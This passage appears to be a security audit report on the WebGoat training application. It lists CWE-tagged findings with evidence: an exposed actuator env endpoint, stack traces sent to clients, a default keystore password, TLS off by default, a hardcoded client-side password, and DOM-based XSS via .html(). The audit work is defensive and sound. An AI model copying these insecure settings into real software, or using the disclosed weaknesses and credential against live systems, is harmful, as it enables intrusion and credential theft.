management.health.db.enabled=true
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `env` and `configprops` endpoints are exposed over the web. Unless separately secured, any user who can reach the application can retrieve the entire Spring environment and configuration, including secrets such as `WEBGOAT_KEYSTORE_PASSWORD`, OAuth client secret, and database credentials (env placeholders are resolvable via env endpoint post-boot). `health` with `show-details=always` additionally leaks internal infrastructure details. Combined with line 6 showing the server can be bound to other hosts via `WEBGOAT_HOST`, this is a direct information-disclosure channel to credentials.

### [MEDIUM] Stack traces disclosed to clients on all errors
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: With `include-stacktrace=always`, every error response returns a full Java stack trace to the client. Stack traces reveal internal class names, package structure, file paths, library versions, SQL/Hibernate fragments, and sometimes parameter values, materially aiding further attacks (e.g., crafting exploits for deserialization or SpEL issues).

### [MEDIUM] Hardcoded default keystore password in configuration
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The PKCS12 keystore password defaults to the trivially guessable value `password`, and the keystore itself is shipped in the classpath (`classpath:goatkeystore.pkcs12`, line 13). Anyone with the application JAR can extract the keystore and open it with this well-known password, recovering the TLS private key and enabling impersonation of the server (relevant when TLS is enabled via `WEBGOAT_SSLENABLED=true`).

### [LOW] TLS disabled by default
- **File**: `src/main/resources/application-webgoat.properties:16`
- **CWE**: CWE-319 (Cleartext Transmission of Sensitive Information)
- **Evidence**:
```
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
```
- **Explanation**: TLS is off unless explicitly enabled, so sessions (including login credentials for the WebGoat user accounts) are transmitted in cleartext by default and can be intercepted by anyone on the network path.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [LOW] Hardcoded credentials in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password is hardcoded in JavaScript shipped to every client. Anyone can view the page source and recover the credential for user "Jerry", allowing them to authenticate as that user. Credentials must never be embedded in client-side code; users should supply their own credentials.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM-based XSS via `.html()` injection of server-controlled feedback/output
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js`:171-182
- **CWE**: CWE-79
- **Evidence**:
```js
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    ...
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
```
- **Explanation**: `renderFeedback` and `renderOutput` insert the server-supplied `feedback` and `output` fields from the AJAX response directly into the DOM via `.html()`, without sanitization. Additionally, `removeSlashesFromJSON` strips backslash escapes, defeating any server-side escaping that relies on `\u003c`-style encoding (e.g., Jackson's default escaping of `<` becomes `\u003c`, which this regex converts back to `<`). Any lesson/endpoint that reflects user input in feedback or output (which is the norm in a vulnerable-app training context) allows an attacker to execute arbitrary JavaScript in the session of the viewing user, leading to session hijacking or account takeover. Fix by inserting content as text (`.text()`) or sanitizing with DOMPurify.
